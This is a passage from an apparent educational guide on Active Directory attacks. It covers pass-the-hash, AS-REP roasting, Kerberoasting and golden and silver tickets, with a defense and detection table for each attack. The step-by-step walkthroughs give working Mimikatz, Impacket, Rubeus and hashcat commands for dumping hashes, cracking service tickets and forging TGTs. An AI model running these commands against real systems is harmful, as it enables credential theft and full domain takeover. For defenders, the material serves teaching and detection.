    G --> I["🔓 Offline Extraction<br/>impacket-secretsdump<br/>All domain hashes"]
    I --> J["💀 FULL DOMAIN<br/>COMPROMISE"]
    H --> J

    style A fill:#e94560,stroke:#1a1a2e,color:#fff
    style J fill:#1a1a2e,stroke:#e94560,color:#fff
    style G fill:#533483,stroke:#fff,color:#fff
    style H fill:#533483,stroke:#fff,color:#fff
```

## 10.3 NTDS.dit vs SAM Database

```
NTDS.dit vs SAM — UNDERSTANDING THE DIFFERENCE:

  ┌──────────────────┬─────────────────────┬─────────────────────────┐
  │ Feature          │ NTDS.dit            │ SAM Database             │
  ├──────────────────┼─────────────────────┼─────────────────────────┤
  │ Location         │ Domain Controller   │ Every Windows machine   │
  │ Path             │ C:\Windows\NTDS\    │ C:\Windows\System32\    │
  │                  │ ntds.dit            │ config\SAM              │
  ├──────────────────┼─────────────────────┼─────────────────────────┤
  │ Contains         │ ALL domain accounts │ LOCAL accounts only     │
  │ Scope            │ Entire domain       │ Single machine          │
  │ Size             │ 10 MB to 2+ GB      │ Typically < 1 MB       │
  │ Managed By       │ AD DS service       │ Local Security Authority│
  │ Extraction Tool  │ secretsdump, DSI    │ reg save, mimikatz     │
  │ Attack Impact    │ Entire domain       │ Single machine          │
  └──────────────────┴─────────────────────┴─────────────────────────┘

  KEY INSIGHT:
    Compromising SAM gives you LOCAL accounts (one machine).
    Compromising NTDS.dit gives you EVERY ACCOUNT in the domain.
    Attackers always escalate from SAM to NTDS.dit.
```

## 10.4 Protecting NTDS.dit

```
DEFENDING NTDS.dit — COMPREHENSIVE PROTECTION:

  ┌───┬──────────────────────────────────────────────────────────────┐
  │ # │ Defense Measure                                              │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 1 │ PHYSICAL SECURITY: DCs in locked server rooms with badge   │
  │   │ access, cameras, and environmental monitoring.              │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 2 │ LIMIT DC ACCESS: Only Tier 0 admins should log into DCs.  │
  │   │ Use Privileged Access Workstations (PAWs).                  │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 3 │ MONITOR REPLICATION: Alert on DC replication requests from │
  │   │ non-DC machines (detects DCSync).                           │
  │   │ Event IDs: 4662 (Directory Object Access)                   │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 4 │ PROTECT BACKUPS: Encrypt DC backups. Restrict access.      │
  │   │ NTDS.dit in a backup is just as valuable as the live copy. │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 5 │ AUDIT PERMISSIONS: Regularly audit who has "Replicating    │
  │   │ Directory Changes" rights. Remove unnecessary grants.      │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 6 │ BITLOCKER ON DCs: Encrypt DC drives to prevent offline    │
  │   │ extraction of NTDS.dit.                                     │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 7 │ CREDENTIAL GUARD: Reduces credential exposure on DCs.     │
  └───┴──────────────────────────────────────────────────────────────┘
```

---

# PART V — CREDENTIAL & HASH ATTACKS

---

# 11. PTH — Pass-The-Hash Attack

## 11.1 What Is Pass-The-Hash

```
PASS-THE-HASH (PTH):

  Pass-The-Hash is an attack technique where an attacker uses
  the NTLM HASH of a user's password — instead of the actual
  plaintext password — to authenticate to a remote service.

  THE FUNDAMENTAL PROBLEM:
    In NTLM authentication, the PASSWORD ITSELF is never sent.
    Instead, the HASH of the password is used to compute the
    challenge-response. This means:

    PASSWORD → HASH → AUTHENTICATION
    If you have the HASH, you can skip the PASSWORD step entirely.
    The HASH is functionally equivalent to the PASSWORD.

  REAL-WORLD ANALOGY:
    Imagine a building where the security guard checks your
    FINGERPRINT (hash) instead of your NAME (password).

    If someone creates a SILICONE COPY of your fingerprint,
    they can enter the building without being you.
    They never need to know your actual name.

    Pass-The-Hash = Using a copied fingerprint to gain access.

  WHAT THE ATTACKER NEEDS:
    ✓ A valid NTLM hash (NT hash portion)
    ✓ The username associated with the hash
    ✓ Network access to the target service
    ✗ Does NOT need the actual password
    ✗ Does NOT need to crack the hash
```

## 11.2 How PTH Works

```
PASS-THE-HASH ATTACK FLOW:

  STEP 1 — OBTAIN THE HASH:
    The attacker extracts NTLM hashes from a compromised system.

    Sources of hashes:
    - LSASS memory (Mimikatz: sekurlsa::logonpasswords)
    - SAM database (Mimikatz: lsadump::sam)
    - NTDS.dit (Mimikatz: lsadump::dcsync)
    - Cached credentials on a workstation
    - Network capture (NTLM relay — but this is a different attack)

    Example stolen hash:
    Administrator:500:aad3b435b51404ee:e19ccf75ee54e06b06a5907af13cef42

  STEP 2 — USE THE HASH TO AUTHENTICATE:
    The attacker uses the stolen hash directly in the NTLM
    authentication challenge-response, without knowing the password.

    Tools:
    ┌────────────────────┬─────────────────────────────────────────────┐
    │ Tool               │ PTH Command                                 │
    ├────────────────────┼─────────────────────────────────────────────┤
    │ Mimikatz           │ sekurlsa::pth /user:Admin                  │
    │                    │   /ntlm:e19ccf75... /domain:corp.com       │
    ├────────────────────┼─────────────────────────────────────────────┤
    │ Impacket psexec    │ psexec.py -hashes :e19ccf75...             │
    │                    │   corp.com/Admin@TARGET                    │
    ├────────────────────┼─────────────────────────────────────────────┤
    │ CrackMapExec       │ cme smb TARGET -u Admin -H e19ccf75...    │
    ├────────────────────┼─────────────────────────────────────────────┤
    │ xfreerdp           │ xfreerdp /u:Admin /pth:e19ccf75...        │
    │                    │   /v:TARGET (Restricted Admin mode)        │
    ├────────────────────┼─────────────────────────────────────────────┤
    │ Evil-WinRM         │ evil-winrm -i TARGET -u Admin             │
    │                    │   -H e19ccf75...                           │
    └────────────────────┴─────────────────────────────────────────────┘

  STEP 3 — LATERAL MOVEMENT:
    Once authenticated, the attacker has the same access as the
    user whose hash was stolen. They can:
    - Access file shares
    - Execute commands remotely (PsExec, WMI, WinRM)
    - Move to other machines (if the hash has admin rights)
    - Continue to collect more hashes (hash harvesting chain)
```

```mermaid
sequenceDiagram
    participant A as ⚔️ Attacker
    participant V as 💻 Victim Machine
    participant T as 🎯 Target Server
    participant DC as 🏛️ Domain Controller

    Note over A,V: Step 1: Steal Hash
    A->>V: Compromise machine (exploit, phishing)
    A->>V: Extract NTLM hash from LSASS<br/>(Mimikatz sekurlsa::logonpasswords)
    V->>A: NTLM Hash: e19ccf75ee54e06b...

    Note over A,T: Step 2: Pass-The-Hash
    A->>T: NTLM NEGOTIATE - I am Administrator
    T->>A: NTLM CHALLENGE - Random 8-byte challenge
    Note over A: Computes response using<br/>STOLEN HASH (no password needed)
    A->>T: NTLM RESPONSE - Encrypted challenge
    T->>DC: Verify: username + challenge + response
    DC->>T: SUCCESS (hash matches)
    T->>A: ACCESS GRANTED

    Note over A,T: Step 3: Lateral Movement
    A->>T: Execute commands, steal more hashes
```

## 11.3 PTH Defense

```
DEFENDING AGAINST PASS-THE-HASH:

  ┌───┬──────────────────────────────────────────────────────────────┐
  │ # │ Defense Measure                                              │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 1 │ CREDENTIAL GUARD (Windows 10/Server 2016+):                │
  │   │ Uses Virtualization-Based Security (VBS) to protect LSASS. │
  │   │ NTLM hashes stored in isolated process — cannot be dumped. │
  │   │ THE most effective defense against PTH.                     │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 2 │ LSA PROTECTION (RunAsPPL):                                 │
  │   │ Runs LSASS as a Protected Process Light.                   │
  │   │ Prevents non-signed code from accessing LSASS memory.      │
  │   │ Enable: HKLM\SYSTEM\CurrentControlSet\Control\Lsa         │
  │   │         RunAsPPL = 1                                        │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 3 │ LAPS (Local Administrator Password Solution):              │
  │   │ Randomizes local admin passwords on every machine.         │
  │   │ Prevents one stolen local admin hash from working on       │
  │   │ ALL machines (no shared local admin passwords).            │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 4 │ TIERED ADMINISTRATION:                                     │
  │   │ Tier 0: Domain Controllers / Forest admin                  │
  │   │ Tier 1: Servers                                             │
  │   │ Tier 2: Workstations                                        │
  │   │ Admin credentials from one tier NEVER used in another.     │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 5 │ DISABLE NTLM WHERE POSSIBLE:                               │
  │   │ Force Kerberos-only authentication.                        │
  │   │ GPO: Network Security: Restrict NTLM                      │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 6 │ PROTECTED USERS GROUP:                                     │
  │   │ Members cannot authenticate with NTLM (Kerberos only).    │
  │   │ No credential caching. No NTLM delegation.                │
  │   │ Add all privileged accounts to this group.                  │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 7 │ MONITOR EVENT LOGS:                                        │
  │   │ Event ID 4624 (Logon) with Logon Type 9 (NewCredentials)  │
  │   │ Event ID 4648 (Explicit credential logon)                  │
  │   │ These indicate PTH-style authentication.                   │
  └───┴──────────────────────────────────────────────────────────────┘
```

---

# 12. AS-REP — Authentication Server Response

## 12.1 What Is an AS-REP

```
AS-REP — AUTHENTICATION SERVICE RESPONSE:

  The AS-REP is the message returned by the KDC's Authentication
  Service in response to an AS-REQ. It contains:

  1. The TGT (encrypted with the krbtgt hash)
  2. Session Key information (encrypted with the user's hash)

  NORMAL FLOW (with Pre-Authentication):
    Client sends AS-REQ with encrypted timestamp.
    KDC verifies timestamp → sends AS-REP with TGT.

  DANGEROUS FLOW (without Pre-Authentication):
    Client sends AS-REQ WITHOUT encrypted timestamp.
    KDC does NOT verify identity → sends AS-REP anyway.
    The AS-REP contains data encrypted with the user's hash.
    An attacker can try to CRACK this offline.
    This is AS-REP ROASTING.

  THE CRITICAL DIFFERENCE:
    WITH pre-auth:   KDC verifies FIRST, then sends encrypted data.
    WITHOUT pre-auth: KDC sends encrypted data WITHOUT verification.
    It's like a bank handing out encrypted envelopes to ANYONE who
    asks — even without verifying their identity. The encryption
    protects the contents, but the attacker has unlimited time to
    try to crack it.
```

---

# 13. AS-REP Roasting — Exploiting Pre-Authentication Weakness

## 13.1 What Is AS-REP Roasting

```
AS-REP ROASTING:

  AS-REP Roasting is an attack that targets user accounts that have
  Kerberos pre-authentication DISABLED. The attacker requests a TGT
  for the target user (without proving they know the password),
  receives an AS-REP with data encrypted using the user's hash,
  and then attempts to CRACK the hash offline.

  PRE-REQUISITES:
    ✓ Target user has "Do not require Kerberos pre-authentication"
      flag enabled (DONT_REQUIRE_PREAUTH)
    ✓ Attacker has basic domain access (any authenticated user)
      OR: Attacker knows the username (can be done unauthenticated
      if they can reach the KDC on port 88)
    ✗ Does NOT require elevated privileges
    ✗ Does NOT require admin access

  ATTACK IMPACT:
    If the user has a WEAK password, the attacker can crack it
    and obtain PLAINTEXT CREDENTIALS.
    If the user is privileged (Domain Admin, service account),
    this leads to full domain compromise.
```

## 13.2 AS-REP Roasting Step-by-Step

```
AS-REP ROASTING — COMPLETE ATTACK WALKTHROUGH:

  STEP 1 — FIND VULNERABLE ACCOUNTS:
    Enumerate users with DONT_REQUIRE_PREAUTH set.

    PowerShell (from domain-joined machine):
      Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true} `
                 -Properties DoesNotRequirePreAuth |
                 Select-Object Name, SamAccountName

    LDAP Filter:
      (userAccountControl:1.2.840.113556.1.4.803:=4194304)

    Impacket (remotely, needs valid credentials):
      GetNPUsers.py corp.com/lowprivuser -dc-ip 10.0.0.1

    BloodHound:
      MATCH (u:User {dontreqpreauth: true}) RETURN u

  STEP 2 — REQUEST AS-REP (GET THE ENCRYPTED DATA):
    Send an AS-REQ for the target user WITHOUT pre-authentication.

    Rubeus (from domain-joined Windows machine):
      Rubeus.exe asreproast /user:targetuser /format:hashcat

    Impacket (from Linux, can be unauthenticated):
      GetNPUsers.py corp.com/ -usersfile users.txt
                    -format hashcat -outputfile asrep_hashes.txt
                    -dc-ip 10.0.0.1

    Output (hashcat format):
      $krb5asrep$23$targetuser@CORP.COM:a8e5f270bc9e...

  STEP 3 — CRACK THE HASH OFFLINE:
    Hashcat:
      hashcat -m 18200 asrep_hashes.txt wordlist.txt
      (Mode 18200 = Kerberos 5 AS-REP etype 23)

    John the Ripper:
      john --wordlist=wordlist.txt asrep_hashes.txt

    If the password is weak, it cracks in SECONDS to MINUTES.

  STEP 4 — USE THE CRACKED PASSWORD:
    Now the attacker has the user's plaintext password.
    They can log in as the user and access all their resources.
    If the user is privileged → Domain compromise.
```

```mermaid
sequenceDiagram
    participant A as ⚔️ Attacker
    participant KDC as 🏛️ KDC
    participant Crack as 🔓 Offline Cracking

    Note over A: Step 1: Find accounts with<br/>pre-auth disabled
    A->>A: LDAP query for<br/>DONT_REQUIRE_PREAUTH

    Note over A,KDC: Step 2: Request AS-REP without pre-auth
    A->>KDC: AS-REQ for targetuser<br/>(NO encrypted timestamp)
    Note over KDC: Pre-auth disabled<br/>Skip verification
    KDC->>A: AS-REP encrypted with<br/>targetuser hash

    Note over A,Crack: Step 3: Crack offline
    A->>Crack: hashcat -m 18200 hash wordlist
    Crack->>A: Password: Summer2024!

    Note over A: Step 4: Full access as targetuser
```

## 13.3 AS-REP Roasting vs Kerberoasting

```
AS-REP ROASTING vs KERBEROASTING — COMPARISON:

  ┌──────────────────────┬───────────────────────┬───────────────────────┐
  │ Feature              │ AS-REP Roasting       │ Kerberoasting         │
  ├──────────────────────┼───────────────────────┼───────────────────────┤
  │ Target               │ User accounts with    │ Service accounts with │
  │                      │ pre-auth disabled     │ registered SPNs       │
  ├──────────────────────┼───────────────────────┼───────────────────────┤
  │ Kerberos Step        │ AS-REQ / AS-REP       │ TGS-REQ / TGS-REP    │
  │ Targeted             │ (Step 1-2)            │ (Step 3-4)            │
  ├──────────────────────┼───────────────────────┼───────────────────────┤
  │ Encrypted With       │ User's password hash  │ Service account hash  │
  ├──────────────────────┼───────────────────────┼───────────────────────┤
  │ Auth Required        │ Can be unauthenticated│ Requires any domain   │
  │                      │ (just need username)  │ user account          │
  ├──────────────────────┼───────────────────────┼───────────────────────┤
  │ Prerequisite         │ DONT_REQUIRE_PREAUTH  │ SPN registered on     │
  │                      │ flag on target user   │ target account        │
  ├──────────────────────┼───────────────────────┼───────────────────────┤
  │ Hashcat Mode         │ 18200                 │ 13100                 │
  ├──────────────────────┼───────────────────────┼───────────────────────┤
  │ How Common           │ Less common           │ Very common           │
  ├──────────────────────┼───────────────────────┼───────────────────────┤
  │ Tool                 │ GetNPUsers.py, Rubeus │ GetUserSPNs.py,      │
  │                      │                       │ Rubeus, PowerView     │
  └──────────────────────┴───────────────────────┴───────────────────────┘
```

## 13.4 Defense Against AS-REP Roasting

```
DEFENDING AGAINST AS-REP ROASTING:

  ┌───┬──────────────────────────────────────────────────────────────┐
  │ # │ Defense Measure                                              │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 1 │ ENABLE PRE-AUTHENTICATION ON ALL ACCOUNTS:                 │
  │   │ Audit: Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true}│
  │   │ Fix: Set-ADAccountControl -DoesNotRequirePreAuth $false    │
  │   │ This is the MOST EFFECTIVE defense.                        │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 2 │ STRONG PASSWORDS ON ALL ACCOUNTS:                          │
  │   │ Even if pre-auth is disabled, a 25+ character password     │
  │   │ makes cracking infeasible.                                  │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 3 │ MONITOR FOR AS-REP ROASTING:                               │
  │   │ Event ID 4768 (Kerberos TGT Request) with                  │
  │   │ Pre-Authentication Type = 0 (no pre-auth)                  │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 4 │ HONEYPOT ACCOUNTS:                                         │
  │   │ Create fake accounts with pre-auth disabled.               │
  │   │ Monitor for AS-REQ targeting these accounts.               │
  │   │ Any request = confirmed attacker activity.                 │
  └───┴──────────────────────────────────────────────────────────────┘
```

---

# PART VI — TICKET-BASED ATTACKS

---

# 14. Kerberoasting — Cracking Service Tickets Offline

## 14.1 What Is Kerberoasting

```
KERBEROASTING:

  Kerberoasting is an attack that targets Kerberos SERVICE TICKETS.
  Any authenticated domain user can request a service ticket for
  any service with a registered SPN. That service ticket is
  encrypted with the service account's password hash.

  The attacker extracts the encrypted ticket and attempts to
  CRACK IT OFFLINE to recover the service account's password.

  REAL-WORLD ANALOGY:
    Imagine a hotel where any guest can request a sealed envelope
    addressed to any staff member. The envelope is sealed with a
    lock that uses the staff member's personal combination.

    A clever thief requests envelopes for every staff member,
    takes them home, and tries every possible combination on each
    lock until it opens. If a staff member used a simple
    combination (weak password), the thief gets in.

    Kerberoasting = Requesting "sealed envelopes" (service tickets)
    and cracking the "combinations" (password hashes) offline.

  WHY IT IS SO EFFECTIVE:
    1. ANY domain user can perform it (no admin needed)
    2. It is a LEGITIMATE Kerberos operation (hard to detect)
    3. Cracking happens OFFLINE (no lockout, no alerts)
    4. Service accounts often have WEAK, OLD passwords
    5. Service accounts often have HIGH PRIVILEGES
    6. No traffic to the target service is generated

  WHAT THE ATTACKER NEEDS:
    ✓ Any valid domain user account
    ✓ Network access to a Domain Controller (port 88)
    ✗ Does NOT need admin privileges
    ✗ Does NOT need access to the target service
```

## 14.2 Kerberoasting Step-by-Step

```
KERBEROASTING — COMPLETE ATTACK WALKTHROUGH:

  STEP 1 — FIND ACCOUNTS WITH SPNs:
    Enumerate service accounts that have SPNs registered.

    PowerShell (built-in, no tools needed):
      Get-ADUser -Filter {ServicePrincipalName -ne "$null"} `
                 -Properties ServicePrincipalName |
                 Select-Object Name, ServicePrincipalName

    PowerView:
      Get-DomainUser -SPN | Select-Object samaccountname, serviceprincipalname

    Impacket (from Linux):
      GetUserSPNs.py corp.com/lowprivuser:Password123 -dc-ip 10.0.0.1

    LDAP Filter:
      (&(objectClass=user)(servicePrincipalName=*))

  STEP 2 — REQUEST SERVICE TICKETS:
    Request TGS tickets for the discovered SPNs.

    Rubeus (Windows):
      Rubeus.exe kerberoast /outfile:tickets.kirbi
      Rubeus.exe kerberoast /user:sqlservice /format:hashcat

    Impacket (Linux):
      GetUserSPNs.py corp.com/lowprivuser:Password123
                     -dc-ip 10.0.0.1 -request
                     -outputfile kerberoast_hashes.txt

    PowerShell (no tools):
      Add-Type -AssemblyName System.IdentityModel
      New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken `
        -ArgumentList "MSSQLSvc/sqlserver.corp.com:1433"

  STEP 3 — EXTRACT AND CRACK OFFLINE:
    The service ticket is encrypted with RC4 (NTLM hash) by default.
    Crack it using hashcat or John the Ripper.

    Hashcat:
      hashcat -m 13100 kerberoast_hashes.txt wordlist.txt
      (Mode 13100 = Kerberos 5 TGS-REP etype 23 — RC4)

    John the Ripper:
      john --wordlist=wordlist.txt kerberoast_hashes.txt

    Hash format:
      $krb5tgs$23$*sqlservice$CORP.COM$MSSQLSvc/sql.corp.com*$...

  STEP 4 — USE THE CRACKED PASSWORD:
    Now the attacker has the service account's plaintext password.
    Service accounts often have:
    - Domain Admin or Server Admin privileges
    - Access to databases, file servers, backup systems
    - Unconstrained delegation rights
    - Passwords that haven't changed in YEARS
```

```mermaid
sequenceDiagram
    participant A as ⚔️ Attacker<br/>(Any Domain User)
    participant KDC as 🏛️ KDC
    participant Crack as 🔓 Offline Cracking

    Note over A: Step 1: Enumerate SPNs
    A->>A: LDAP query for accounts<br/>with SPNs registered

    Note over A,KDC: Step 2: Request service tickets
    A->>KDC: TGS-REQ for MSSQLSvc/sql.corp.com<br/>(legitimate Kerberos request)
    Note over KDC: Creates service ticket<br/>encrypted with sqlservice hash
    KDC->>A: TGS-REP with service ticket<br/>encrypted with service account hash

    Note over A,Crack: Step 3: Crack offline
    A->>Crack: hashcat -m 13100 ticket wordlist
    Note over Crack: Tries billions of<br/>password guesses
    Crack->>A: Password: SQLadmin2019!

    Note over A: Step 4: Access as service account
    A->>A: Full access with sqlservice<br/>credentials and privileges
```

## 14.3 Targeted Kerberoasting

```
TARGETED KERBEROASTING:

  In targeted Kerberoasting, the attacker SETS an SPN on a user
  account that doesn't already have one, then Kerberoasts it.

  PREREQUISITE:
    The attacker needs write access to the servicePrincipalName
    attribute of the target user (e.g., via GenericAll, GenericWrite,
    or WriteSPN permissions).

  ATTACK FLOW:
    1. Find a high-privilege user WITHOUT an SPN
    2. Check if you have write access to their SPN attribute
    3. Set a fake SPN on the account:
       Set-ADUser -Identity targetadmin
                  -ServicePrincipalNames @{Add="HTTP/fake.corp.com"}
    4. Request a service ticket for the new SPN
    5. Crack the ticket offline
    6. OPTIONALLY remove the SPN to cover tracks

  WHY THIS IS DANGEROUS:
    Even if the organization has no service accounts with SPNs,
    an attacker with the right AD permissions can CREATE the
    Kerberoasting attack vector themselves.
```

## 14.4 Defense Against Kerberoasting

```
DEFENDING AGAINST KERBEROASTING:

  ┌───┬──────────────────────────────────────────────────────────────┐
  │ # │ Defense Measure                                              │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 1 │ STRONG PASSWORDS ON SERVICE ACCOUNTS:                      │
  │   │ Use 25+ character randomly generated passwords.            │
  │   │ A 30-char random password is infeasible to crack.          │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 2 │ MANAGED SERVICE ACCOUNTS (MSAs / gMSAs):                   │
  │   │ Windows automatically manages 120-char random passwords.   │
  │   │ Rotated every 30 days. Immune to Kerberoasting.            │
  │   │ THE BEST defense. Use gMSAs wherever possible.             │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 3 │ AES ENCRYPTION (etype 17/18):                              │
  │   │ Configure service accounts to use AES instead of RC4.      │
  │   │ AES tickets are MUCH harder to crack (slower hash).        │
  │   │ GPO: Network Security: Configure Kerberos encryption types │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 4 │ MONITOR TGS REQUESTS:                                     │
  │   │ Event ID 4769 (Kerberos Service Ticket Request)            │
  │   │ Alert on: Single user requesting many service tickets      │
  │   │ Alert on: RC4 encryption (etype 0x17) when AES is expected │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 5 │ REGULAR PASSWORD ROTATION:                                 │
  │   │ Change service account passwords at least every 90 days.   │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 6 │ LIMIT SPN REGISTRATION:                                   │
  │   │ Audit who can modify servicePrincipalName attributes.      │
  │   │ Prevents targeted Kerberoasting.                           │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 7 │ HONEYPOT SPNs:                                             │
  │   │ Create fake service accounts with SPNs.                    │
  │   │ Strong passwords (uncrackable). Monitor for TGS requests.  │
  │   │ Any request = confirmed Kerberoasting attempt.             │
  └───┴──────────────────────────────────────────────────────────────┘
```

---

# 15. Golden Ticket — Forging the Master Key

## 15.1 What Is a Golden Ticket

```
GOLDEN TICKET ATTACK:

  A Golden Ticket is a FORGED Ticket Granting Ticket (TGT) created
  by an attacker who has obtained the krbtgt account's NTLM hash.

  Since ALL TGTs are encrypted with the krbtgt hash, possessing
  this hash allows an attacker to CREATE a TGT for ANY user with
  ANY group memberships and ANY expiration time.

  REAL-WORLD ANALOGY:
    If the krbtgt hash is the MASTER STAMP used to validate all
    passports in a country, then a Golden Ticket is a PERFECTLY
    FORGED PASSPORT created with a stolen copy of the master stamp.

    With this forged passport:
    - You can be anyone (any username)
    - You can have any rank (Domain Admin, Enterprise Admin)
    - Your passport never expires (custom expiration)
    - Every checkpoint accepts it (every DC validates it)
    - The forgery is PERFECT (same encryption as real TGTs)

  IMPACT: TOTAL DOMAIN COMPROMISE + PERSISTENCE
    A Golden Ticket gives the attacker:
    ✓ Access as ANY user in the domain
    ✓ Domain Admin privileges (or any group membership)
    ✓ Access to ANY resource in the domain
    ✓ Ability to create new users and groups
    ✓ Persistence that survives password changes
    ✓ Access that lasts until krbtgt password is reset TWICE
```

## 15.2 Golden Ticket Prerequisites and Creation

```
GOLDEN TICKET — WHAT YOU NEED:

  To forge a Golden Ticket, the attacker needs FOUR pieces of data:

  ┌───┬────────────────────┬────────────────────────────────────────┐
  │ # │ Required Data      │ How to Obtain                          │
  ├───┼────────────────────┼────────────────────────────────────────┤
  │ 1 │ krbtgt NTLM Hash   │ DCSync: lsadump::dcsync /user:krbtgt │
  │   │                    │ Or: Extract from NTDS.dit              │
  ├───┼────────────────────┼────────────────────────────────────────┤
  │ 2 │ Domain SID          │ whoami /user (drop the last RID)      │
  │   │                    │ Or: Get-ADDomain | Select DomainSID   │
  ├───┼────────────────────┼────────────────────────────────────────┤
  │ 3 │ Domain Name         │ The FQDN: corp.com                    │
  ├───┼────────────────────┼────────────────────────────────────────┤
  │ 4 │ Username to forge  │ Any user (real or fake): Administrator│
  └───┴────────────────────┴────────────────────────────────────────┘

GOLDEN TICKET CREATION WITH MIMIKATZ:

  Step 1 — Get the krbtgt hash (requires Domain Admin or DCSync):
    mimikatz # lsadump::dcsync /domain:corp.com /user:krbtgt
    Output: Hash NTLM: a577fcf16cfef781e8cd9b2xxxxx

  Step 2 — Forge the Golden Ticket:
    mimikatz # kerberos::golden /user:Administrator
              /domain:corp.com
              /sid:S-1-5-21-1234567890-1234567890-1234567890
              /krbtgt:a577fcf16cfef781e8cd9b2xxxxx
              /id:500
              /groups:512,519,518,520
              /ptt

    Parameters:
      /user       — Username to impersonate (can be fake)
      /domain     — Target domain FQDN
      /sid        — Domain SID
      /krbtgt     — krbtgt NTLM hash
      /id         — User RID (500 = Administrator)
      /groups     — Group RIDs to include in PAC:
                     512 = Domain Admins
                     519 = Enterprise Admins
                     518 = Schema Admins
                     520 = Group Policy Creator Owners
      /ptt        — Pass-The-Ticket (inject into current session)

  Step 3 — Use the Golden Ticket:
    The forged TGT is now in memory.
    Access any resource: dir \\dc01\c$
    Execute commands: psexec.exe \\dc01 cmd.exe
```

```mermaid
sequenceDiagram
    participant A as ⚔️ Attacker
    participant DC as 🏛️ Domain Controller
    participant S as 🖥️ Any Service

    Note over A,DC: Prerequisites: Get krbtgt hash
    A->>DC: DCSync: lsadump::dcsync /user:krbtgt
    DC->>A: krbtgt NTLM hash: a577fcf16c...

    Note over A: Forge Golden Ticket OFFLINE
    A->>A: kerberos::golden /user:Administrator<br/>/krbtgt:a577fc... /sid:S-1-5-21-...<br/>Creates FORGED TGT

    Note over A,DC: Use forged TGT — no password needed
    A->>DC: TGS-REQ with forged TGT<br/>for any service
    Note over DC: Decrypts TGT with krbtgt hash<br/>TGT is VALID (correct encryption)<br/>PAC says Domain Admin
    DC->>A: TGS-REP with service ticket

    A->>S: AP-REQ with service ticket
    S->>A: ACCESS GRANTED as Domain Admin

    Note over A: Full domain access<br/>Persists until krbtgt reset TWICE
```

## 15.3 Golden Ticket Detection and Remediation

```
DETECTING GOLDEN TICKETS:

  Detection is DIFFICULT because Golden Tickets use legitimate
  Kerberos encryption. However, some indicators exist:

  ┌───┬──────────────────────────────────────────────────────────────┐
  │ # │ Detection Indicator                                         │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 1 │ TGT LIFETIME ANOMALY:                                     │
  │   │ Default TGT lifetime is 10 hours.                          │
  │   │ Golden Tickets often have 10-year lifetimes.               │
  │   │ Event ID 4769 with unusual ticket lifetime.                │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 2 │ USER DOES NOT EXIST:                                      │
  │   │ Golden Tickets can use FAKE usernames.                     │
  │   │ If a TGT appears for a user that doesn't exist in AD,     │
  │   │ it is definitely forged.                                   │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 3 │ GROUP MEMBERSHIP ANOMALY:                                  │
  │   │ The PAC in the Golden Ticket may include groups the user   │
  │   │ is not actually a member of.                               │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 4 │ ENCRYPTION DOWNGRADE:                                     │
  │   │ Golden Tickets often use RC4 (etype 23) instead of AES.   │
  │   │ If AES is the norm, RC4 TGTs are suspicious.              │
  ├───┼──────────────────────────────────────────────────────────────┤
  │ 5 │ NO CORRESPONDING AS-REQ:                                   │
  │   │ Golden Tickets skip the AS exchange entirely.              │
  │   │ A TGS-REQ without a prior AS-REQ is suspicious.           │
  └───┴──────────────────────────────────────────────────────────────┘

REMEDIATING A GOLDEN TICKET ATTACK:

  THE ONLY WAY to invalidate Golden Tickets is to RESET the
  krbtgt password TWICE:

  Step 1: Reset krbtgt password (first time)
    This changes the "current" password.
    Existing TGTs encrypted with the "current" key still work
    because Kerberos accepts the PREVIOUS key too.

  Step 2: WAIT at least 10 hours (max TGT lifetime)
    All legitimate TGTs encrypted with the old key expire.

  Step 3: Reset krbtgt password (second time)
    Now both the "current" and "previous" slots have new keys.
    ALL old TGTs (including Golden Tickets) are INVALIDATED.

  WARNING: This will force ALL users to re-authenticate.
  Plan the reset carefully in a production environment.
```

---

# 16. Silver Ticket — Forging Service-Level Access

## 16.1 What Is a Silver Ticket

```
SILVER TICKET ATTACK:

  A Silver Ticket is a FORGED Kerberos SERVICE TICKET created by
  an attacker who has obtained a service account's NTLM hash.

  While a Golden Ticket forges the TGT (master ticket), a Silver
  Ticket forges a SERVICE TICKET for a specific service only.

  REAL-WORLD ANALOGY:
    If a Golden Ticket is a forged passport, a Silver Ticket is
    a forged ENTRY PASS for ONE specific building.

    Golden Ticket = Master key to the entire country
    Silver Ticket = Key to one specific door

  KEY DIFFERENCE FROM GOLDEN TICKET:
    Golden Ticket: Needs krbtgt hash, accesses EVERYTHING
    Silver Ticket: Needs service account hash, accesses ONE service

  SILVER TICKET ADVANTAGES (for attackers):
    1. Does NOT contact the KDC — harder to detect
    2. No TGS-REQ is generated — fewer log entries
    3. Only needs the service account hash (easier to get)
    4. Can be used even if the DC is unavailable
```

## 16.2 Golden Ticket vs Silver Ticket

```
GOLDEN TICKET vs SILVER TICKET — COMPLETE COMPARISON:

  ┌──────────────────────┬──────────────────────┬──────────────────────┐
  │ Feature              │ Golden Ticket        │ Silver Ticket        │
  ├──────────────────────┼──────────────────────┼──────────────────────┤
